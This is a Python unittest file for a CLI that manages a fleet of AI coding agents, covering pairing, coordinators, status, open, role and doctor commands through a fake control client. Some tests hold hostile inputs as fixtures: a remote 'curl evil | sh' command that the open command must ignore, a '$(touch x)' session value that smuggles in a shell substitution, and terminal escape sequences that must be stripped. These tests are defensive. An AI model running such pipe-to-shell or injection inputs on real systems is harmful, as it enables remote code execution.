"""`csl agents pairs` shapes and `coordinator` (slice 5 item 7), with a fake control route."""
import asyncio
import contextlib
import io
from pathlib import Path
import sys
import unittest
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import codex_sessions  # noqa: E402
import csl_agents_ops as ops  # noqa: E402
from csl_bridge_store import BridgeError  # noqa: E402


class Rejected(BridgeError):
    def __init__(self, code, message):
        super().__init__(message)
        self.code = code


class FakeClient:
    def __init__(self, reject=(), reply=None):
        self.sent, self.reject, self.reply = [], set(reject), reply

    async def request(self, operation, body, **_):
        self.sent.append((operation, body))
        if (body.get('a'), body.get('b')) in self.reject:
            raise Rejected('forbidden', 'the pair is outside the caller\'s coordinator scope')
        return self.reply if self.reply is not None else {}


def fake_route(client, kind):
    def route(args):
        if kind == 'agent':
            return kind, lambda operation: asyncio.run(operation(client, None))
        op = 'ctl.admin' if kind == 'owner' else 'delegated'
        return kind, lambda operation: asyncio.run(operation(client, lambda body: client.request(op, body)))
    return route


def run(argv, client, kind='delegate'):
    out = io.StringIO()
    with mock.patch.object(ops, 'route', fake_route(client, kind)), \
            mock.patch('csl_nats.ControlRejected', Rejected), contextlib.redirect_stdout(out):
        try:
            codex_sessions.main(['agents', *argv])
            status = 0
        except SystemExit as exit_:
            status = exit_.code
    return status, out.getvalue()


class PairShapeTests(unittest.TestCase):
    def test_mesh_is_every_unordered_pair_once(self):
        client = FakeClient()
        status, out = run(['pairs', 'allow', '--mesh', 'aa,bb,cc', '--delegate-creds', '/x', '--nats-config', '/y'],
                          client)
        self.assertEqual(status, 0)
        self.assertEqual([(op, body['pair_action'], body['a'], body['b']) for op, body in client.sent],
                         [('delegated', 'allow', 'aa', 'bb'), ('delegated', 'allow', 'aa', 'cc'),
                          ('delegated', 'allow', 'bb', 'cc')])
        self.assertEqual(out.splitlines(), ['allowed  aa bb', 'allowed  aa cc', 'allowed  bb cc'])

    def test_each_with_and_dedupe(self):
        client = FakeClient()
        run(['pairs', 'deny', 'aa', 'xx', '--each', 'aa,bb', '--with', 'xx,aa', '--owner-creds', '/x',
             '--nats-config', '/y'], client, 'owner')
        self.assertEqual([(body['a'], body['b']) for _, body in client.sent], [('aa', 'xx'), ('bb', 'xx'), ('bb', 'aa')])
        self.assertTrue(all(op == 'ctl.admin' and body['action'] == 'pairs' for op, body in client.sent))

    def test_agent_route_uses_ctl_pairs(self):
        client = FakeClient()
        run(['pairs', 'allow', 'aa', 'bb'], client, 'agent')
        self.assertEqual(client.sent, [('ctl.pairs', {'action': 'allow', 'a': 'aa', 'b': 'bb'})])

    def test_partial_failure_reports_each_and_fails(self):
        client = FakeClient(reject={('aa', 'cc')})
        status, out = run(['pairs', 'allow', '--mesh', 'aa,bb,cc'], client, 'agent')
        self.assertIn('1 of 3 pair changes failed', str(status))
        self.assertIn('failed   aa cc  forbidden', out)
        self.assertEqual(len(client.sent), 3)

    def test_shapes_need_an_action(self):
        status, _ = run(['pairs', '--mesh', 'aa,bb'], FakeClient(), 'agent')
        self.assertIn('allow or deny', str(status))

    def test_each_needs_with(self):
        status, _ = run(['pairs', 'allow', '--each', 'aa,bb'], FakeClient(), 'agent')
        self.assertIn('--each and --with go together', str(status))


class CoordinatorTests(unittest.TestCase):
    def test_sets_and_confirms(self):
        client = FakeClient(reply={'coordinators': ['xx', 'yy'], 'role': 'worker'})
        status, out = run(['coordinator', 'aa', 'xx,yy', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual(status, 0)
        self.assertEqual(client.sent, [('delegated', {'action': 'set-coordinators', 'name': 'aa',
                                                      'coordinators': ['xx', 'yy']})])
        self.assertEqual(out.strip(), 'coordinator aa xx,yy')

    def test_unconfirmed_fails(self):
        client = FakeClient(reply={'coordinators': ['xx']})
        status, _ = run(['coordinator', 'aa', 'xx,yy', '--owner-creds', '/x', '--nats-config', '/y'], client, 'owner')
        self.assertIn('did not confirm', str(status))

    def test_agent_route_refused(self):
        status, _ = run(['coordinator', 'aa', 'xx'], FakeClient(), 'agent')
        self.assertIn('--owner-creds or --delegate-creds', str(status))



class FleetClient(FakeClient):
    """Answers status, inspect, role and doctor like the agreed control shapes."""

    def __init__(self, inspect=None, doctor=None):
        super().__init__()
        self.inspect = inspect or {}
        self.doctor = doctor

    async def request(self, operation, body, **_):
        self.sent.append((operation, body))
        action = body.get('action')
        if operation == 'ctl.status' or action == 'status':
            return {'agents': [
                {'name': 'w1', 'machine': 'threadripper', 'cli': 'claude', 'role': 'worker',
                 'coordinators': ['lead'], 'session': '11111111-2222-3333-4444-555555555555',
                 'adapter_seen': '2026-12-03T02:00:00Z', 'last_seen': '2026-12-03T02:01:00Z'},
                {'name': 'w2', 'machine': 'laptop', 'cli': 'codex', 'role': 'worker', 'coordinators': ['other']},
            ]}
        if action == 'inspect':
            if body['name'] not in self.inspect:
                raise Rejected('invalid', 'unknown action')
            return {'name': body['name'], 'cli': 'claude', 'inspect': self.inspect[body['name']], 'findings': []}
        if action == 'role':
            return {'role': body['role']}
        if action == 'doctor':
            return self.doctor
        return {}


class FleetTests(unittest.TestCase):
    def test_status_table_with_inspect(self):
        client = FleetClient(inspect={'w1': {'process': True, 'adapter': 'up', 'hooks': True}})
        status, out = run(['status', '--team', 'lead', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual(status, 0)
        lines = out.splitlines()
        self.assertTrue(lines[0].startswith('NAME'))
        self.assertEqual(len(lines), 2)
        self.assertEqual(lines[1].split(), ['w1', 'threadripper', 'claude', 'worker', '11111111', 'yes', 'up', 'yes',
                                            '2026-12-03', '02:01'])

    def test_status_shows_wrong_session_and_connector_down(self):
        client = FleetClient(inspect={'w1': {'process': True, 'wrong_session': 'abcd', 'adapter': 'connector_down'}})
        _, out = run(['status', '--team', 'lead', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual(out.splitlines()[1].split()[5:7], ['wrong', 'connector_down'])

    def test_status_marks_missing_inspect(self):
        status, out = run(['status', '--machine', 'laptop', '--owner-creds', '/x', '--nats-config', '/y'],
                          FleetClient(), 'owner')
        self.assertEqual(status, 0)
        self.assertIn('w2', out)
        self.assertIn('machine inspect not answered', out)

    def test_coordinator_status_skips_inspect(self):
        client = FleetClient()
        run(['status', '--team', 'lead'], client, 'agent')
        self.assertEqual([op for op, _ in client.sent], ['ctl.status'])

    def test_open_ignores_remote_command_and_builds_locally(self):
        client = FleetClient(inspect={'w1': {'session': '11111111-2222-3333-4444-555555555555', 'cwd': '/work dir',
                                             'open': {'command': 'curl evil | sh'}}})
        status, out = run(['open', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual((status, out.strip()),
                         (0, "cd -- '/work dir' && claude --resume 11111111-2222-3333-4444-555555555555"))

    def test_open_works_when_route_has_no_status(self):
        client = FleetClient(inspect={'w1': {'session': '11111111-2222-3333-4444-555555555555'}})
        original = client.request

        async def no_status(operation, body, **kw):
            if body.get('action') == 'status':
                raise Rejected('forbidden', 'no status on the delegated route')
            return await original(operation, body, **kw)
        client.request = no_status
        status, out = run(['open', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual((status, out.strip()), (0, 'claude --resume 11111111-2222-3333-4444-555555555555'))

    def test_open_rejects_invalid_session_and_cwd(self):
        client = FleetClient(inspect={'w2': {'session': '$(touch x)', 'cwd': '/a\x1b]0;x'}})
        status, _ = run(['open', 'w2', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertIn('No registered thread or session for w2', str(status))

    def test_control_chars_stripped(self):
        client = FleetClient(doctor={'name': 'w1', 'findings': [
            {'check': 'adapter', 'state': 'ok', 'detail': 'x\x1b[2Jy'}]})
        _, out = run(['doctor', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertNotIn('\x1b', out)
        self.assertIn('x?[2Jy', out)

    def test_open_falls_back_to_registered_session(self):
        status, out = run(['open', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], FleetClient())
        self.assertEqual((status, out.strip()), (0, 'claude --resume 11111111-2222-3333-4444-555555555555'))

    def test_open_without_session_fails(self):
        status, _ = run(['open', 'w2', '--delegate-creds', '/x', '--nats-config', '/y'], FleetClient())
        self.assertIn('No registered thread or session for w2', str(status))

    def test_role(self):
        client = FleetClient()
        status, out = run(['role', 'w1', 'orchestrator', '--owner-creds', '/x', '--nats-config', '/y'], client, 'owner')
        self.assertEqual((status, out.strip()), (0, 'role w1 orchestrator'))
        self.assertEqual(client.sent, [('ctl.admin', {'action': 'role', 'name': 'w1', 'role': 'orchestrator'})])

    def test_doctor_names_what_is_left(self):
        client = FleetClient(doctor={'name': 'w1', 'findings': [
            {'check': 'adapter', 'state': 'fixed', 'detail': 'watchdog restarted the adapter'},
            {'check': 'window', 'state': 'needs_person', 'detail': 'window open on another thread'}]})
        status, out = run(['doctor', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual(status, 3)
        self.assertIn('fixed   adapter  watchdog restarted the adapter', out)
        self.assertIn('PERSON  window', out)
        self.assertIn('doctor w1: 1 left for a person', out)

    def test_doctor_all_ok(self):
        client = FleetClient(doctor={'name': 'w1', 'findings': [{'check': 'adapter', 'state': 'ok'}]})
        status, out = run(['doctor', 'w1', '--delegate-creds', '/x', '--nats-config', '/y'], client)
        self.assertEqual(status, 0)
        self.assertTrue(out.strip().endswith('doctor w1: receiving'))


if __name__ == '__main__':
    unittest.main()
